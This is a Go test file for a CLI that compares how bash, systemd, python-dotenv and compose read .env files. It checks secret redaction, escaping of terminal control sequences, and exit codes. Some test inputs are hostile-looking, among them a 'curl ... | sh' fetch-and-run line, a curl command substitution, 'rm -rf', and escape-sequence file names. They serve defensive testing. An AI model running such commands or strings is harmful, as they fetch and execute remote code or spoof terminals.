package main

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"flag"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/Nikhils-G/rashomon/report"
	"github.com/Nikhils-G/rashomon/report/reporttest"
)

var update = flag.Bool("update", false, "rewrite the golden files")

// The toys replace every real model in this test binary, so the output does
// not change when the lead merges models into models/all.
func init() { reporttest.RegisterSeven() }

func runCLI(args ...string) (stdout, stderr string, code int) {
	var o, e bytes.Buffer
	code = run(args, &o, &e)
	return o.String(), e.String(), code
}

func write(t *testing.T, name, content string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

// TestGolden is a docs-drift check, not a model test: it pins the output
// format (layout, wording, JSON field order) on the toy readers, so a change
// to the format shows up as a diff in testdata/*.txt. The real-model checks of
// what check reports are TestCheckRealModels and TestRealModelsNoValueBytes.
func TestGolden(t *testing.T) {
	newFPKey = func() []byte { return []byte("fixed key for the golden test") }
	defer func() { newFPKey = report.NewFPKey }()
	for _, c := range []struct {
		golden string
		want   int
		args   []string
	}{
		{"check.txt", exitDiffer, []string{"check", "testdata/demo.env"}},
		{"check.json", exitDiffer, []string{"check", "--json", "testdata/demo.env"}},
		{"check-show.txt", exitDiffer, []string{"check", "testdata/demo.env", "--show-values"}},
		{"check-two.txt", exitAgree, []string{"check", "--readers", "systemd, python-dotenv", "testdata/demo.env"}},
	} {
		out, errOut, code := runCLI(c.args...)
		if code != c.want || errOut != "" {
			t.Errorf("%s: exit %d (want %d), stderr %q", c.golden, code, c.want, errOut)
		}
		p := filepath.Join("testdata", c.golden)
		if *update {
			if err := os.WriteFile(p, []byte(out), 0o644); err != nil {
				t.Fatal(err)
			}
			continue
		}
		g, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		if out != string(g) {
			t.Errorf("%s differs from the golden file (go test -update to rewrite):\n%s", c.golden, out)
		}
	}
}

// leaks lists every form in which a value could show up in output.
func leaks(v string) []string {
	return []string{v, report.Escape(v), base64.StdEncoding.EncodeToString([]byte(v)), hex.EncodeToString([]byte(v))}
}

func TestNoValueBytesWithoutShowValues(t *testing.T) {
	secrets := []string{"hunter2-Zq8wX", "s3cr3t#tail-Kp", "\x1b]0;pwn\x07-Vm", "caf\xc3\xa9-\xff-Rt", "QuOtEd-Jj"}
	var file strings.Builder
	for i, s := range secrets {
		file.WriteString("K" + string(rune('A'+i)) + "=" + s + "\n")
	}
	file.WriteString("Q=\"" + secrets[4] + "\"\n")
	p := write(t, "secrets.env", file.String())
	for _, args := range [][]string{{"check", p}, {"check", "--json", p}} {
		out, _, code := runCLI(args...)
		if code != exitDiffer {
			t.Fatalf("%v: exit %d", args, code)
		}
		if !strings.Contains(out, "fp") {
			t.Fatalf("%v: no fingerprint in output:\n%s", args, out)
		}
		for _, s := range secrets {
			for _, form := range append(leaks(s), "s3cr3t", "#tail", "QuOtEd") {
				if strings.Contains(out, form) {
					t.Errorf("%v: output holds value form %q:\n%s", args, form, out)
				}
			}
		}
	}
	// With --show-values the same values do appear, escaped: the scan above can see them.
	out, _, _ := runCLI("check", "--show-values", p)
	if !strings.Contains(out, "hunter2-Zq8wX") || !strings.Contains(out, `\x1b]0;pwn\x07-Vm`) {
		t.Errorf("--show-values does not print the values:\n%s", out)
	}
}

func TestFingerprintsFreshEachRun(t *testing.T) {
	p := write(t, "fp.env", "A=same-value\nB=same-value\n")
	a, _, _ := runCLI("check", "--json", "--readers", "python-dotenv", p)
	b, _, _ := runCLI("check", "--json", "--readers", "python-dotenv", p)
	fp := func(doc string) []string {
		var d struct {
			Keys []struct {
				Readings []struct{ FP string } `json:"readings"`
			} `json:"keys"`
		}
		if err := json.Unmarshal([]byte(doc), &d); err != nil {
			t.Fatal(err)
		}
		return []string{d.Keys[0].Readings[0].FP, d.Keys[1].Readings[0].FP}
	}
	fa, fb := fp(a), fp(b)
	if fa[0] != fa[1] || len(fa[0]) != 6 {
		t.Errorf("equal values got fingerprints %v within one run", fa)
	}
	if fa[0] == fb[0] {
		t.Errorf("two runs gave the same fingerprint %s (1 in 16M chance)", fa[0])
	}
}

func TestTerminalInjection(t *testing.T) {
	hostile := "\x1b[2J\x1b]0;title\x07\x1b]8;;http://x\x1b\\link\x9b31m\u009b31m\u202e\x7f\x00\xff\r"
	p := write(t, "evil\x1b[31m.env", "K"+hostile+"=v"+hostile+"\nOK=1\n")
	for _, args := range [][]string{{"check", "--show-values", p}, {"check", "--show-values", "--json", p}, {"check", p}} {
		out, errOut, _ := runCLI(args...)
		for _, s := range []string{out, errOut} {
			if !utf8.ValidString(s) {
				t.Errorf("%v: output is not valid UTF-8", args[1:])
			}
			for _, r := range s {
				if (r < 0x20 && r != '\n') || (r >= 0x7f && r < 0xa0) || r == '\u202e' {
					t.Errorf("%v: output holds rune %U:\n%s", args[1:], r, s)
					break
				}
			}
		}
		if !strings.Contains(out, `\x1b[2J`) {
			t.Errorf("%v: escaped form missing:\n%s", args[1:], out)
		}
	}
	// Errors print the path escaped too.
	_, errOut, code := runCLI("check", filepath.Join(t.TempDir(), "missing\x1b[31m"))
	if code != exitInput || strings.ContainsRune(errOut, 0x1b) || !strings.Contains(errOut, `missing\x1b[31m`) {
		t.Errorf("missing file: exit %d, stderr %q", code, errOut)
	}
}

func TestExitCodes(t *testing.T) {
	agree := write(t, "agree.env", "A=1\nB\n")
	differ := write(t, "differ.env", "A=1#2\n")
	refused := write(t, "refused.env", "A=1\n!\n")
	unknown := write(t, "unknown.env", "A=x?\n")
	dir := t.TempDir()
	for _, c := range []struct {
		args []string
		want int
	}{
		{[]string{"check", agree}, exitAgree},
		{[]string{"check", "--json", agree}, exitAgree},
		{[]string{"check", differ}, exitDiffer},
		{[]string{"check", "--readers", "python-dotenv,compose", differ}, exitAgree},
		{[]string{"check", refused}, exitDiffer},
		{[]string{"check", unknown}, exitDiffer},
		{[]string{"check", filepath.Join(dir, "missing.env")}, exitInput},
		{[]string{"check", dir}, exitInput},
		{[]string{}, exitUsage},
		{[]string{"nope"}, exitUsage},
		{[]string{"check"}, exitUsage},
		{[]string{"check", agree, differ}, exitUsage},
		{[]string{"check", "--bogus", agree}, exitUsage},
		{[]string{"check", "--readers", "vim", agree}, exitUsage},
		{[]string{"check", "--max-bytes", "0", agree}, exitUsage},
		{[]string{"check", "--max-bytes", "x", agree}, exitUsage},
		{[]string{"check", "--help"}, exitAgree},
		{[]string{"help"}, exitAgree},
	} {
		if _, errOut, code := runCLI(c.args...); code != c.want {
			t.Errorf("%v: exit %d, want %d; stderr %q", c.args, code, c.want, errOut)
		}
	}
}

func TestMaxBytes(t *testing.T) {
	p := write(t, "ten.env", "A=1234567\n") // 10 bytes
	for _, c := range []struct {
		max  string
		want int
	}{{"10", exitAgree}, {"9", exitLimit}, {"1", exitLimit}, {"9223372036854775807", exitAgree}} {
		if _, errOut, code := runCLI("check", "--max-bytes", c.max, p); code != c.want {
			t.Errorf("--max-bytes %s: exit %d, want %d; %s", c.max, code, c.want, errOut)
		}
	}
}

func TestNonRegularFiles(t *testing.T) {
	dir := t.TempDir()
	target := write(t, "real.env", "A=1\n")
	link := filepath.Join(dir, "link.env")
	loop := filepath.Join(dir, "loop.env")
	dirLink := filepath.Join(dir, "dirlink.env")
	for _, l := range [][2]string{{target, link}, {loop, loop}, {dir, dirLink}} {
		if err := os.Symlink(l[0], l[1]); err != nil {
			t.Skip("no symlinks here:", err)
		}
	}
	for _, c := range []struct {
		path string
		want int
	}{{link, exitAgree}, {loop, exitInput}, {dirLink, exitInput}, {dir, exitInput}} {
		if _, errOut, code := runCLI("check", c.path); code != c.want {
			t.Errorf("%s: exit %d, want %d; %s", filepath.Base(c.path), code, c.want, errOut)
		}
	}
	if os.Geteuid() != 0 { // root reads a mode-000 file anyway
		noread := write(t, "noread.env", "A=1\n")
		if err := os.Chmod(noread, 0); err != nil {
			t.Fatal(err)
		}
		if _, _, code := runCLI("check", noread); code != exitInput {
			t.Errorf("mode 000: exit %d, want %d", code, exitInput)
		}
	}
}

// TestCheckRealModels: the exit rule with the real models. Agreement is not
// enough: a reader that runs a command, refuses the file in some environment
// or cannot be followed (its model abstains) makes check exit 1.
func TestCheckRealModels(t *testing.T) {
	realModels(t)
	for _, c := range []struct {
		name, src, readers string
		want               int
		file               []string // each must appear in the text output
	}{
		{"command substitution", "X=$(curl https://example.invalid/x)\n", "bash", exitDiffer,
			[]string{"file: runs a command\n  runs a command  bash\n", "X: runs a command\n  runs a command  bash\n"}},
		{"pipe alone on its line", "curl -s https://example.invalid/x | sh\n", "bash", exitDiffer,
			[]string{"file: unknown\n  unknown  bash\n"}},
		{"pipe after a key", "A=1\ncurl -s https://example.invalid/x | sh\n", "bash", exitDiffer,
			[]string{"file: unknown\n  unknown  bash\n", "A: unknown\n  unknown  bash\n"}},
		{"subshell", "(id)\n", "bash", exitDiffer, []string{"file: unknown\n"}},
		{"redirection", "id > /w/x\n", "bash", exitDiffer, []string{"file: unknown\n"}},
		{"command after a lost line", "A=1 && true\nrm -rf /tmp/x\n", "bash", exitDiffer, []string{"file: unknown\n"}},
		{"required variable", "X=${C:?boom}\n", "compose", exitDiffer,
			[]string{"file: refused in some environments\n  refused in some environments  compose\n", "X: depends on the environment\n  depends on the environment  compose\n", "1 key: 0 match, 0 differ, 0 unknown, 1 read alike by every reader but with no fixed value (see its row)"}},
		{"environment value", "X=$HOME\n", "compose", exitDiffer, []string{"depends on the environment  compose"}},
		{"plain value", "A=1\n", "bash", exitAgree, []string{"file: matches\n  reads it  bash\n"}},
		{"plain value, every reader", "A=1\nB=two\n", "", exitAgree, []string{"2 keys: 2 match, 0 differ, 0 unknown"}},
	} {
		args := []string{"check", write(t, "case.env", c.src)}
		if c.readers != "" {
			args = append(args, "--readers", c.readers)
		}
		out, errOut, code := runCLI(args...)
		if code != c.want {
			t.Errorf("%s: exit %d, want %d; stderr %q\n%s", c.name, code, c.want, errOut, out)
		}
		for _, f := range c.file {
			if !strings.Contains(out, f) {
				t.Errorf("%s: output lacks %q:\n%s", c.name, f, out)
			}
		}
	}
	if _, errOut, _ := runCLI("check", "--help"); !strings.Contains(errOut, "exit 0 only when") {
		t.Errorf("check --help does not state the exit rule:\n%s", errOut)
	}
}

// TestRealModelsNoValueBytes is TestNoValueBytesWithoutShowValues with the
// seven real models: no value, and no part a reader cuts out of one, appears
// in text or JSON output without --show-values.
func TestRealModelsNoValueBytes(t *testing.T) {
	realModels(t)
	newFPKey = report.NewFPKey // random per run, as in production
	secrets := []string{"hunter2-Zq8wX", "s3cr3t#tail-Kp", "\x1b]0;pwn\x07-Vm", "caf\xc3\xa9-\xff-Rt", "QuOtEd-Jj", "multi\\nline-Wd"}
	var file strings.Builder
	for i, s := range secrets {
		file.WriteString("K" + string(rune('A'+i)) + "=" + s + "\n")
	}
	file.WriteString("Q=\"" + secrets[4] + "\"\nS='" + secrets[0] + "'\nH=" + secrets[1][:6] + " #" + secrets[1][7:] + "\n")
	p := write(t, "secrets.env", file.String())
	for _, args := range [][]string{{"check", p}, {"check", "--json", p}} {
		out, _, code := runCLI(args...)
		if code != exitDiffer && code != exitAgree {
			t.Fatalf("%v: exit %d", args, code)
		}
		if !strings.Contains(out, "fp") {
			t.Fatalf("%v: no fingerprint in output:\n%s", args, out)
		}
		for _, s := range secrets {
			for _, form := range append(leaks(s), "s3cr3t", "tail-Kp", "QuOtEd", "hunter2", "pwn", "Wd") {
				if strings.Contains(out, form) {
					t.Errorf("%v: output holds value form %q:\n%s", args, form, out)
				}
			}
		}
	}
	if out, _, _ := runCLI("check", "--show-values", p); !strings.Contains(out, "hunter2-Zq8wX") {
		t.Errorf("--show-values does not print the values:\n%s", out)
	}
}
